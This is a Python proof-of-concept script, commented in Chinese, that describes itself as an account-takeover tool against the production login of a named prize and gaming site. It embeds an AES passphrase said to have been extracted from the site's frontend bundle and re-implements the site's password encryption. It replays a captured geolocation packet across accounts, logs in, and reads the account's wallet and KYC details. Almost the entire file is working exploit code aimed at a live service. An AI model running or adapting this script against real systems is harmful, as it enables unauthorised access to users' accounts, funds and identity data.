#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
prizeriot.com 生产玩家登录账号接管 PoC
- 前端硬编码 CryptoJS passphrase -> 复刻 CryptoJS.AES.encrypt(text, passphrase).toString()
- 复用一份真实 GeoComply geopacket（与登录账号无绑定，可跨账号重放）
- POST /api/auth/login 拿 access-token 会话，GET /api/proxy/user 读钱包

依赖: pip install pycryptodome requests
用法: python3 prizeriot_login_aespass_replay_geopacket_ato.py <geopacket_file> <username> <plaintext_password>
"""
import base64, hashlib, json, os, sys

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

BASE = "https://prizeriot.com"
# 2026-11 时点从 Next.js 生产 bundle module 58782 提取的硬编码 passphrase（字符串/十六进制形式）
AES_PASSPHRASE = "e3709d70507c4f7195db773b7b0b216e6cb1000a2661cd934b6511e3e40c718c"


def evp_bytes_to_key(passphrase: bytes, salt: bytes, key_len=32, iv_len=16):
    """OpenSSL EVP_BytesToKey(MD5, count=1) —— CryptoJS 'Salted' 格式所用 KDF"""
    d, prev = b"", b""
    while len(d) < key_len + iv_len:
        prev = hashlib.md5(prev + passphrase + salt).digest()
        d += prev
    return d[:key_len], d[key_len:key_len + iv_len]


def cryptojs_encrypt(plaintext: str, passphrase: str = AES_PASSPHRASE) -> str:
    """等价于 CryptoJS.AES.encrypt(plaintext, passphrase).toString()"""
    salt = os.urandom(8)
    key, iv = evp_bytes_to_key(passphrase.encode(), salt)
    ct = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plaintext.encode(), 16))
    return base64.b64encode(b"Salted__" + salt + ct).decode()


def cryptojs_decrypt(cipher: str, passphrase: str = AES_PASSPHRASE) -> str:
    """自检用：反向解密，确认与前端算法一致"""
    raw = base64.b64decode(cipher)
    assert raw[:8] == b"Salted__", "not CryptoJS openssl-salted format"
    salt, ct = raw[8:16], raw[16:]
    key, iv = evp_bytes_to_key(passphrase.encode(), salt)
    from Crypto.Util.Padding import unpad
    return unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16).decode()


def login(geopacket: str, username: str, plaintext_password: str, timeout=30):
    cipher = cryptojs_encrypt(plaintext_password)
    assert cryptojs_decrypt(cipher) == plaintext_password  # 本地自检

    body = {"username": username, "password": cipher, "geopacket": geopacket}
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json",
        "Referer": BASE + "/login",
        "Origin": BASE,
        "x-geo-packet": geopacket,          # 与 body.geopacket 同一份，均可
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                      "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    }
    s = requests.Session()
    r = s.post(BASE + "/api/auth/login", json=body, headers=headers, timeout=timeout)
    return s, r


def wallet(sess):
    r = sess.get(BASE + "/api/proxy/user", timeout=30)
    return r


def main():
    if len(sys.argv) < 4:
        print(__doc__)
        sys.exit(1)
    gp_file, username, password = sys.argv[1], sys.argv[2], sys.argv[3]
    geopacket = open(gp_file, "rb").read().decode().strip()

    sess, r = login(geopacket, username, password)
    print("[*] login status:", r.status_code)
    try:
        j = r.json()
    except Exception:
        print(r.text[:500]); return
    print(json.dumps(j, ensure_ascii=False)[:600])
    print("[*] cookies:", sess.cookies.get_dict().keys())

    if r.status_code == 200 and j.get("data", {}).get("user"):
        u = j["data"]["user"]
        print(f"[+] 接管成功 userId={u.get('userId')} username={u.get('username')} "
              f"kyc={u.get('isKycVerified')} veriff={(u.get('userDetails') or {}).get('veriffStatus')}")
        w = wallet(sess)
        print("[*] /api/proxy/user ->", w.status_code, w.text[:800])
    else:
        print("[-] 失败，错误:", j)


if __name__ == "__main__":
    main()
